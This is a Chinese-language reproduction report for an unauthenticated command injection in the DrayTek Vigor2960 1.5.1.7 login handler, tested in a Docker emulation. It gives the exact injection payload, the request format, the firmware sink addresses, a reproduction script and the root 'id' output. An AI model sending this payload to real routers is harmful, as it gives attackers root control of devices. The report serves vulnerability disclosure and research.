# VULN-login-appuser-otp-pw-cmdinj —— DrayTek Vigor2960 1.5.1.7 未认证 `action=login` appuser/OTP 分支双引号命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `login` 处理器（vaddr 0x2ba84，无会话闸）。`formusername` / `formpassword` / `formcaptcha` 经 base64 解码后，密码过 0xadf8 过滤器（只把 `; % \` | > TAB LF CR` 换 `+`，保留 `"`、`'`、空格、`&`、`<`、`#`）。`getpwnam(username)` 失败时 0x2b70c 调到 0x2ae0c：读 `appuser` 配置，找 section 名与用户名相同、类型 `userprofile`、且 `usemotp=enable`（且 `state != disable`、`sysuser != false`、`ssltunnel_config.ssltunnel.status != disable`，出厂 `enable`）的段，然后在 0x2b014 拼出
  `system("/usr/sbin/otp_check.sh \"<username>\" \"<password>\" >/dev/NULL ")`
  密码在双引号内未转义，`"` 闭合参数、`&` 分隔命令；重定向目标拼错成 `/dev/NULL`，所以命令输出留在 CGI stdout 并出现在 HTTP 响应正文里
- 触发：未认证 POST `/cgi-bin/mainfunction.cgi`，
  `action=login&formusername=base64(w8mRV860901)&formpassword=base64(x"&id&echo RV-860901fe76d1dc70eb97c59f&")&formcaptcha=base64(null)&rtick=1`
- 可观察现象（对照 → 触发）：
  - 对照（无对应 appuser section 的用户名 + 注入密码）：HTTP 200 正文 `nil`
  - 对照（同名用户，密码去掉双引号 `x&id&`）：HTTP 200 正文 `nil`
  - 触发：HTTP 200 正文 `RV-860901fe76d1dc70eb97c59f\nuid=0(root) gid=0(root)\nContent-type: text/html\r\n\r\nnilFAIL\n`（注入的 `id` 以 root 执行并经 HTTP 响应回显）
  - 对照 2（`usemotp=disable` 后同样负载）：HTTP 200 正文 `nil`
- 证据（本目录）：
  - `evidence/VULN-login-appuser-otp-pw-cmdinj.pcap` —— 70 帧真实 dumpcap 抓包（sha256 `bd13cccb647d625109f8870ce166464a446bbc6e36e5ed89a4aa1129fae37e08`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-login-appuser-otp-pw-cmdinj.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 前置条件：设备上存在一个 `usemotp=enable` 的 appuser `userprofile` 段，且其 section 名可被猜到。**出厂配置没有这样的段**——PoC 自己通过容器内 `uci` 创建（`appuser.<user>=userprofile`、`appuser.<user>.usemotp=enable`、`uci commit appuser`），用户名由本次 nonce 派生（`w8m<tag>`）
- 另需 `ssltunnel_config.ssltunnel.status=enable`（出厂即 `enable`；PoC 检查并记录）
- 实验夹具：每次 login 探针前把 `/fw/tmp/login_ip`（登录失败计数器）重置为 `{}`（`acc_ctrl.access_control.fail_times=2`）
- 无需任何会话；HTTP 即可（不需要 HTTPS 分支）
- 注入回显依赖重定向目标 `/dev/NULL` 拼写错误（不存在），否则只会有 `/dev/null` 静默执行
- 不在本报告范围：真机；不依赖前置条件的攻击（低权限用户可创建该段的路径见 `VULN-uciavm-appuser-escalation`）；与本固件其它 login 注入点（如 `VULN-login-2fa-username-cmdinj`）的合并

## 3. 复现环境

- 固件：DrayTek Vigor2960 `1.5.1.7_Beta`（revision 8229）；镜像 `draytek-vigor2960:1.5.1.7`
- 架构：ARM 32-bit（qemu-user 仿真），vendor lighttpd（mod_cgi 调 `mainfunction.cgi`，chroot `/fw`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 draytek-vigor2960:1.5.1.7`（本次实际用容器 `vigor2960-rv3`、宿主端口 18123，抓包 filter `tcp port 18123`）
- 容器内改动（PoC 幂等自备）：`uci set appuser.<user>=userprofile`、`uci set appuser.<user>.usemotp=enable`、`uci commit appuser`；`/fw/tmp/login_ip` 重置

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
     "$PROJ/poc/vuln-login-appuser-otp-pw-cmdinj.py" \
     --target http://127.0.0.1:18096 --cve VULN-login-appuser-otp-pw-cmdinj \
     --project "$PROJ" --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-login-appuser-otp-pw-cmdinj.py --target http://127.0.0.1:18096`
（`REPRO_NONCE` 由 `repro-verify.sh` 注入；PoC 把它放进每个请求的 `X-Repro-Nonce` 头，并在注入命令的 `echo` 里回显出来）。
本次实际运行：容器 `vigor2960-rv3`，`--target http://127.0.0.1:18123`，抓包 filter `tcp port 18123`。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-login-appuser-otp-pw-cmdinj.pcap`，70 帧，sha256 `bd13cccb647d625109f8870ce166464a446bbc6e36e5ed89a4aa1129fae37e08`
- 本次运行 nonce：`RV-860901fe76d1dc70eb97c59f`（见 `MANIFEST.json`；PCAP 里可检索到 5 处，含请求头 `X-Repro-Nonce`、请求里的 `echo <nonce>` 与响应正文里回显的 nonce）；`verified_at`：`2026-12-22T04:23:22Z`（见 `MANIFEST.json`）
- 抓包溯源（`evidence/MAP.tsv` 行）：iface=`any`，filter=`tcp port 18123`，started_at=`2026-12-22T04:22:28Z`，stopped_at=`2026-12-22T04:22:39Z`，tag=`rv-VULN-login-appuser-otp-pw-cmdinj-1797913348-2564958`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-860901fe76d1dc70eb97c59f`
- 复核：`capinfos evidence/VULN-login-appuser-otp-pw-cmdinj.pcap`；`grep -a 'RV-860901fe76d1dc70eb97c59f' evidence/VULN-login-appuser-otp-pw-cmdinj.pcap`
- 逐流摘要（`tshark -r evidence/VULN-login-appuser-otp-pw-cmdinj.pcap -Y 'http.request.method' -T fields -e frame.number -e http.request.method -e http.request.uri`）：

| 帧 | 请求 | 响应 |
|---|---|---|
| 6 | POST `/cgi-bin/mainfunction.cgi`（上下文：无 section 的用户名 + 注入密码） | 12: 200 |
| 22 | POST（对照：同名用户、密码 `x&id&` 无双引号） | 28: 200 |
| 38 | POST（触发：`w8mRV860901` + `x"&id&echo <nonce>&"`） | 50: 200 |
| 60 | POST（对照 2：`usemotp=disable` 后同样负载） | 66: 200 |

### 5.2 关键响应

- 上下文（`w8mnouser<tag>` + 注入负载）：HTTP 200 正文 `nil`
- 对照（`w8m<tag>` + 密码 `x&id&` 无双引号）：HTTP 200 正文 `nil`
- 触发：HTTP 200 正文（除换行）`RV-860901fe76d1dc70eb97c59f` / `uid=0(root) gid=0(root)` / `Content-type: text/html` / `nilFAIL`——`id` 的原样输出（root）与本次 nonce 同现于 HTTP 响应
- 对照 2（`usemotp=disable`）：HTTP 200 正文 `nil`

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 前提 | `uci get appuser.<user>.usemotp`；`uci get ssltunnel_config.ssltunnel.status` | `enable`；`enable` | 符合（PoC 幂等设置） |
| 上下文 | 无 appuser section 的用户名 + `x"&id&echo <nonce>&"` | 不进 appuser/OTP 分支，正文无 uid= | HTTP 200 正文 `nil` |
| 对照 | 同名用户，密码 `x&id&`（无 `"`） | 无注入，正文无 uid= | HTTP 200 正文 `nil` |
| 触发 | 同名用户 + `x"&id&echo <nonce>&"` | 正文含 `uid=0(root)` 与 nonce | HTTP 200 `RV-860901fe76d1dc70eb97c59f\nuid=0(root) gid=0(root)\n...` |
| 对照 2 | `usemotp=disable` + 同负载 | 不进 OTP 分支，正文无 uid= | HTTP 200 正文 `nil` |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真里验证，未上真机，未测其它固件版本
- 前置条件（`usemotp=enable` 的 appuser 段）**不在出厂配置里**，PoC 用 `uci` 在容器内自建；本报告不把它说成出厂可利用
- 只执行了 `id` 与 `echo <nonce>`，没有做破坏性/持久化操作
- PoC 只用了 4 次 login 探针（每次前重置失败计数器）；没测重复失败后的真实锁定行为
- 与 `VULN-login-2fa-username-cmdinj`（另一 sink 0x18a9c、需要 2FA 配置）不同，未做合并验证
- hunt 阶段的封存事件在 `../draytek_vigor2960_1.5.1.7_build/hunt/findings/VULN-login-appuser-otp-pw-cmdinj.md`，与本复现交付互相独立

## 8. 参考

- `mainfunction.cgi` login 0x2ba84；base64 0xb180；过滤器 0xac80 / 0xadf8；0x2b70c → 0x2ae0c（appuser）→ 0x2b014 `snprintf`（fmt 0x359d0）→ 0x2b02c `system`；ssltunnel 状态检查 0x2af70
- 相关缺陷：`VULN-uciavm-appuser-escalation`（低权限用户可创建 appuser 段）、`VULN-login-2fa-username-cmdinj`（同 action 的另一注入点，round 10）
